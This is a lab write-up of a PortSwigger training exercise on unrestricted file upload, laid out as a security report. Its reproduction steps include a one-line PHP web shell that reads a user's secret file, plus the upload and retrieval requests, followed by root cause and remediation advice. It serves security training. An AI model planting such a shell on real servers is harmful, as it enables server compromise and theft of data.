# Remote Code Execution via Web Shell Upload

## Training Environment

- **Platform:** PortSwigger Web Security Academy
- **Lab:** Remote code execution via web shell upload
- **Difficulty:** Apprentice
- **Category:** File Upload Vulnerabilities
- **Vulnerability:** Unrestricted File Upload / RCE
- **Status:** Solved

**Lab URL:** https://portswigger.net/web-security/file-upload/lab-file-upload-remote-code-execution-via-web-shell-upload

**CVSS 3.1:** `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` — **8.8 High**

**Evidence:** [request](../evidence/lab-12-request.png)

> This report documents testing in an intentionally vulnerable training environment. It is not a real-world bug bounty finding.

---

## 1. Summary

The avatar upload function does not validate the uploaded file type.

Uploading a PHP web shell allows arbitrary commands to be executed on the server.

The secret file of the user `carlos` was read through the uploaded shell.

---

## 2. Steps to Reproduce

### Step 1: Capture the Upload Request

Log in and upload an avatar image. Capture the request:

    POST /my-account/avatar HTTP/2
    Content-Type: multipart/form-data; boundary=...

    --... Content-Disposition: form-data; name="avatar"; filename="test.png"

### Step 2: Upload a Web Shell

Replace the file with a PHP shell named `shell.php`:

    <?php echo file_get_contents('/home/carlos/secret'); ?>

Submit the upload request.

### Step 3: Access the Shell

Request the uploaded file:

    GET /files/avatars/shell.php HTTP/2

The response contains the contents of `/home/carlos/secret`.

### Step 4: Submit the Secret

Submit the retrieved secret to solve the lab.

---

## 3. Expected Behavior

The application should validate the uploaded file type and store uploaded files in a location where they cannot be executed.

---

## 4. Observed Behavior

The application accepts a `.php` file and serves it from a web-accessible directory, where it is executed by the server.

---

## 5. Security Impact

### Confirmed Impact

An attacker can execute arbitrary code on the server and read files accessible to the web server user.

### Potential Impact

Full server compromise, data theft, and lateral movement.

---

## 6. Root Cause

The application does not validate file type and stores uploaded files in an executable web directory.

---

## 7. Remediation

1. Validate file type using an allowlist and check file content, not only the extension.
2. Store uploaded files outside the web root or in a directory where execution is disabled.
3. Rename uploaded files and serve them through a controlled handler.
4. Apply least privilege to the web server user.

---

## 8. Tools Used

- Burp Suite Community Edition
- Burp Repeater
- Web Browser
- PortSwigger Web Security Academy

---

## 9. Key Takeaways

- File upload without validation can lead to remote code execution.
- Extension checks alone are not sufficient.
- Uploaded files should never be stored in an executable directory.
- A web shell is a small script that gives the attacker command execution.

---

## 10. References

- [PortSwigger: File Upload Vulnerabilities](https://portswigger.net/web-security/file-upload)
- [OWASP: File Upload Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html)
